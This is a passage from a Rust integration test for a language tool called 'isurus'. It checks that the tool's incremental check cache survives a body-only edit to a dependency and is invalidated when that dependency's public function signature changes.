    let c2 = Command::new(isurus_bin())
        .current_dir(&dir)
        .args(["check", "main.isr"])
        .output()
        .unwrap();
    assert!(c2.status.success());
    assert!(stdout_norm(&c2).contains("ok: main.isr (cached)"), "{}", stdout_norm(&c2));

    // Edit math.isr body only (pub signature unchanged) -> early cutoff preserves check cache hit!
    std::fs::write(
        &dep,
        "mod math\npub fn add(a: i64, b: i64) -> i64 {\n    let res = a + b\n    return res\n}\n",
    )
    .unwrap();
    let c3 = Command::new(isurus_bin())
        .current_dir(&dir)
        .args(["check", "main.isr"])
        .output()
        .unwrap();
    assert!(c3.status.success());
    assert!(
        stdout_norm(&c3).contains("ok: main.isr (cached)"),
        "expected early cutoff cache hit after body-only edit, got:\n{}",
        stdout_norm(&c3)
    );

    // Edit math.isr pub signature -> invalidates cache and triggers re-check.
    std::fs::write(
        &dep,
        "mod math\npub fn add(a: i64, b: i64, c: i64) -> i64 { return a + b + c }\n",
    )
    .unwrap();
    let c4 = Command::new(isurus_bin())
        .current_dir(&dir)
        .args(["check", "main.isr"])
        .output()
        .unwrap();
    assert!(!c4.status.success(), "expected arity mismatch after pub signature change");

    let stats = Command::new(isurus_bin())
        .current_dir(&dir)
        .args(["cache", "stats"])
        .output()
        .unwrap();
    assert!(stats.status.success());
    assert!(
        stdout_norm(&stats).contains("isurus cache stats:"),
        "{}",
        stdout_norm(&stats)
    );

    let _ = std::fs::remove_dir_all(&dir);
}

